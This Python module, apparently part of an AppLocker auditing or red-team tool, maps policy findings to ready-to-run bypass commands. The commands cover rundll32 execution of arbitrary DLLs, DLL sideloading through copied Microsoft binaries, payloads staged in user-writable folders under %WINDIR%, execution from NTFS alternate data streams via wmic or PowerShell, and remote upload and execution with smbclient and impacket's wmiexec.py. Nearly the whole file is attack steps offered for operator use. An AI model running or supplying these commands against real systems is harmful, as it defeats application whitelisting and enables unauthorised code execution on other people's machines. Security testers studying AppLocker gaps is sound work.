"""DLL sideloading, writable path, ADS, and Rundll32 command generators."""

from __future__ import annotations

from gatekeeper.analyser.models import PolicyFinding


def _dll_rundll32(finding: PolicyFinding) -> list[dict]:
    """Rundll32 execution when DLL rules are not configured."""
    return [
        {
            "title": "Rundll32 Arbitrary DLL Execution",
            "description": (
                "DLL rules are not configured — execute any DLL via Rundll32"
            ),
            "command": (
                '# Execute custom DLL export\n'
                'rundll32.exe C:\\Windows\\Tasks\\payload.dll,EntryPoint\n\n'
                '# Execute with ordinal\n'
                'rundll32.exe C:\\Windows\\Tasks\\payload.dll,#1'
            ),
            "notes": [
                "DLL rules are NOT enforced — any DLL can be loaded",
                "Stage DLL to a writable directory first",
                "Rundll32 calls the specified export function",
            ],
        },
    ]


def _dll_sideload(finding: PolicyFinding) -> list[dict]:
    """DLL sideloading via legitimate executables."""
    return [
        {
            "title": "DLL Sideloading",
            "description": (
                "Place a malicious DLL where an allowed EXE will load it "
                "(DLL search order hijacking)"
            ),
            "command": (
                '# 1. Identify an allowed EXE that loads a DLL from its directory\n'
                '# Common targets: legitimate Microsoft binaries\n\n'
                '# 2. Copy the EXE to a writable directory\n'
                'copy C:\\Windows\\System32\\target.exe C:\\Windows\\Tasks\\\n\n'
                '# 3. Place your DLL with the expected name in the same directory\n'
                'copy payload.dll C:\\Windows\\Tasks\\expected_name.dll\n\n'
                '# 4. Execute the legitimate EXE — it loads your DLL\n'
                'C:\\Windows\\Tasks\\target.exe'
            ),
            "notes": [
                "Works because DLL rules are not enforced",
                "The EXE is allowed by path rules, your DLL loads unchecked",
                "Use Process Monitor to find DLLs loaded from the EXE directory",
            ],
        },
    ]


def _writable_path_copy(finding: PolicyFinding) -> list[dict]:
    """Copy payload to writable directory within allowed paths."""
    return [
        {
            "title": "Writable Path Execution",
            "description": (
                "Copy executable to a writable subdirectory within an "
                "allowed AppLocker path"
            ),
            "command": (
                '# Copy payload to writable directory\n'
                'copy payload.exe C:\\Windows\\Tasks\\payload.exe\n\n'
                '# Execute from the allowed path\n'
                'C:\\Windows\\Tasks\\payload.exe\n\n'
                '# Alternative writable locations:\n'
                '# C:\\Windows\\Temp\\\n'
                '# C:\\Windows\\tracing\\\n'
                '# C:\\Windows\\System32\\spool\\drivers\\color\\\n'
                '# C:\\Windows\\System32\\Tasks\\\n'
                '# C:\\Windows\\System32\\com\\dmp\\'
            ),
            "notes": [
                "These directories are writable by standard users",
                "They fall under the %WINDIR%\\* allow rule",
                "AppLocker allows execution from any path matching the rule",
            ],
        },
    ]


def _ads_execution(finding: PolicyFinding) -> list[dict]:
    """Alternate Data Stream execution."""
    return [
        {
            "title": "Alternate Data Stream (ADS) Execution",
            "description": (
                "Hide and execute payload via NTFS Alternate Data Streams"
            ),
            "command": (
                '# Write payload to an ADS on an allowed file\n'
                'type payload.exe > "C:\\Windows\\Tasks\\legit.txt:payload.exe"\n\n'
                '# Execute via wmic (if available)\n'
                'wmic process call create '
                '"C:\\Windows\\Tasks\\legit.txt:payload.exe"\n\n'
                '# Or via PowerShell\n'
                'powershell -c "Start-Process C:\\Windows\\Tasks\\legit.txt:payload.exe"'
            ),
            "notes": [
                "ADS are hidden from standard directory listings",
                "Execution from ADS may be blocked on newer Windows versions",
                "Check if WMIC is available and not blocked",
            ],
        },
    ]


def _dll_gap_linux(finding: PolicyFinding) -> list[dict]:
    """Remote DLL execution commands for Linux toolset."""
    return [
        {
            "title": "Remote DLL Execution (No DLL Rules)",
            "description": "Exploit missing DLL rules remotely via impacket",
            "command": (
                '# Upload DLL to writable directory via SMB\n'
                'smbclient //TARGET/C$ -U DOMAIN/user%pass '
                '-c "put payload.dll Windows\\\\Tasks\\\\payload.dll"\n\n'
                '# Execute via wmiexec\n'
                'wmiexec.py DOMAIN/user:pass@TARGET '
                '"rundll32.exe C:\\Windows\\Tasks\\payload.dll,EntryPoint"'
            ),
            "notes": [
                "DLL rules are NOT enforced — any DLL can be loaded",
                "Upload to writable dir, then execute via Rundll32",
                "Replace DOMAIN/user:pass@TARGET with valid credentials",
            ],
        },
    ]


def _dll_gap_windows(finding: PolicyFinding) -> list[dict]:
    """Local DLL exploitation commands."""
    steps = []
    steps.extend(_dll_rundll32(finding))
    steps.extend(_dll_sideload(finding))
    return steps


def _writable_path_linux(finding: PolicyFinding) -> list[dict]:
    """Remote writable path exploitation via impacket."""
    return [
        {
            "title": "Remote Writable Path Execution",
            "description": "Upload and execute from writable AppLocker path remotely",
            "command": (
                '# Upload payload to writable directory\n'
                'smbclient //TARGET/C$ -U DOMAIN/user%pass '
                '-c "put payload.exe Windows\\\\Tasks\\\\payload.exe"\n\n'
                '# Execute from allowed writable path\n'
                'wmiexec.py DOMAIN/user:pass@TARGET '
                '"C:\\Windows\\Tasks\\payload.exe"'
            ),
            "notes": [
                "C:\\Windows\\Tasks is within the default %WINDIR%\\* allow rule",
                "Standard users can write to this directory",
                "Replace DOMAIN/user:pass@TARGET with valid credentials",
            ],
        },
    ]


def _writable_path_windows(finding: PolicyFinding) -> list[dict]:
    """Local writable path exploitation."""
    steps = []
    steps.extend(_writable_path_copy(finding))
    steps.extend(_ads_execution(finding))
    return steps


# Registry mapping commands_key to generator functions
OTHER_COMMANDS = {
    "dll_gap": _dll_gap_windows,
    "dll_gap_linux": _dll_gap_linux,
    "dll_gap_windows": _dll_gap_windows,
    "writable_path": _writable_path_windows,
    "writable_path_linux": _writable_path_linux,
    "writable_path_windows": _writable_path_windows,
}
